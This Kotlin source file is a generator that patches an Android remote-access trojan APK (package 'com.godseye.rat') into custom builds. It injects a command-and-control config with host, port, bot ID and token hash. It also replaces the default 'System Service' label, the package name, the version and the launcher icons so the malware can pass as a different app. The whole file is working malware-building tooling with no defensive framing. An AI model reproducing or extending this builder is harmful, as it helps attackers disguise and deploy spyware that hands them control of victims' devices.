package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>,
    val versionName: String = "1.0",
    val versionCode: Int    = 1
)

object ApkPatcher {

    private const val ALIGN = 4096

    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): ByteArray {
        val cfg = """{"c2_host":"${spec.c2Host}","c2_port":${spec.c2Port},"bot_id":"${spec.botId}","gen_id":"${spec.genId}","token_hash":"${spec.tokenHash}","scheme":"${spec.scheme}","path":"/ws"}"""
            .toByteArray()

        val out = File(workDir, "patched.apk").apply { delete() }

        // Build density→bytes map from iconSet
        // IconForge keys: "res/mipmap-mdpi", "res/mipmap-hdpi", "res/mipmap-xhdpi", etc.
        // Extract just the density part: "mdpi", "hdpi", "xhdpi", etc.
        val densityMap: Map<String, ByteArray> = spec.iconSet
            .mapKeys { (k, _) -> k.substringAfterLast("-") } // "mdpi","hdpi","xhdpi","xxhdpi","xxxhdpi"

        ZipInputStream(baseApk.inputStream()).use { zin ->
            ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    when {
                        // config.json
                        name == "assets/config.json" -> data = cfg

                        // strings.xml — app label
                        name == "res/values/strings.xml" && spec.appLabel.isNotBlank() -> {
                            val txt = String(data, Charsets.UTF_8)
                            val re = Regex("""(<string name="app_name">)[^<]*(</string>)""")
                            data = re.replace(txt) {
                                "${it.groupValues[1]}${spec.appLabel}${it.groupValues[2]}"
                            }.also { s ->
                                // Also replace any hardcoded label
                            }.replace("System Service", spec.appLabel)
                             .replace("__APP_NAME__", spec.appLabel)
                             .toByteArray(Charsets.UTF_8)
                        }

                        // AndroidManifest — binary patch pkg + label + version
                        name == "AndroidManifest.xml" -> {
                            data = patchManifest(data, spec)
                        }

                        // Icons — match by density name in path
                        // e.g. "res/mipmap-hdpi-v4/ic_launcher.png" contains "hdpi"
                        name.endsWith(".png") && densityMap.isNotEmpty() -> {
                            val fname = name.substringAfterLast('/')
                            if (fname.startsWith("ic_launcher") || fname.startsWith("ic_round")) {
                                // Extract density from path e.g. "mipmap-hdpi-v4" → "hdpi"
                                val density = name.substringAfter("mipmap-")
                                    .substringBefore("-v").substringBefore("/")
                                val icon = densityMap[density]
                                    ?: densityMap.values.firstOrNull() // fallback to any icon
                                if (icon != null) data = icon
                            }
                        }
                    }

                    val isStored = name == "resources.arsc"
                    val isSo    = name.endsWith(".so")
                    val entry   = ZipEntry(name)

                    if (isStored || isSo) {
                        entry.method = ZipEntry.STORED
                        entry.size   = data.size.toLong()
                        entry.crc    = crc32(data)
                    } else {
                        entry.method = ZipEntry.DEFLATED
                    }

                    if (entry.method == ZipEntry.STORED) {
                        val pad = alignmentPad(name)
                        if (pad > 0) entry.extra = ByteArray(pad) { 0 }
                    }

                    zout.putNextEntry(entry)
                    zout.write(data)
                    zout.closeEntry()
                    e = zin.nextEntry
                }
            }
        }

        return out.readBytes()
    }

    private fun patchManifest(data: ByteArray, spec: PatchSpec): ByteArray {
        var p = data
        if (spec.pkgName.isNotBlank())   p = replaceUtf16(p, "com.godseye.rat", spec.pkgName)
        if (spec.appLabel.isNotBlank()) {
            p = replaceUtf16(p, "System Service", spec.appLabel)
            p = replaceUtf16(p, "__APP_NAME__",   spec.appLabel)
        }
        if (spec.versionName != "1.0")   p = replaceUtf16(p, "1.0", spec.versionName)
        return p
    }

    private fun replaceUtf16(data: ByteArray, find: String, replace: String): ByteArray {
        val fb = find.toByteArray(Charsets.UTF_16LE)
        val rb = replace.toByteArray(Charsets.UTF_16LE)
        val out = java.io.ByteArrayOutputStream(data.size + 32)
        var i = 0
        while (i < data.size) {
            if (i + fb.size <= data.size &&
                data.copyOfRange(i, i + fb.size).contentEquals(fb)) {
                val slot = ByteArray(fb.size)
                rb.copyInto(slot, 0, 0, minOf(rb.size, fb.size))
                out.write(slot)
                i += fb.size
            } else { out.write(data[i].toInt()); i++ }
        }
        return out.toByteArray()
    }

    private fun alignmentPad(name: String): Int {
        val headerGuess = 30 + name.toByteArray(Charsets.UTF_8).size
        val needed = (ALIGN - (headerGuess % ALIGN)) % ALIGN
        return if (needed == 0) 0 else needed
    }

    private fun crc32(b: ByteArray): Long { val c = CRC32(); c.update(b); return c.value }
}
